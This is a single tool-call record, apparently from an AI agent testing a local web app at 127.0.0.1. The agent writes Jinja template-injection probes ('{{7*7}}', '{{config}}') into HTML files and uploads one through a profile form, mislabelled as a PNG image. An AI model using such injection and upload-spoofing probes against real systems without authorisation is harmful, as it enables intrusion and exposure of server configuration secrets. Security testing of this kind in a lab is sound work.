# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"上传含 Jinja 表达式的文件到 profile 接口，观察保存路径与响应","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cd /tmp \u0026\u0026 printf '{{7*7}}' \u003e poc.html \u0026\u0026 printf '{{config}}' \u003e poc2.html \u0026\u0026 echo '--- upload poc.html ---' \u0026\u0026 curl -s -i -b cj.txt -F 'name=John' -F 'lastname=Doe' -F 'email=john@example.com' -F 'loan_amount=10000.0' -F 'loan_term_months=60' -F 'monthly_payment=212.47' -F 'image_profile=@/tmp/poc.html;filename=poc.html;type=image/png' http://127.0.0.1:32931/update_profile | head -40","timeout":40},"identifier":"upload_jinja_file"}
```

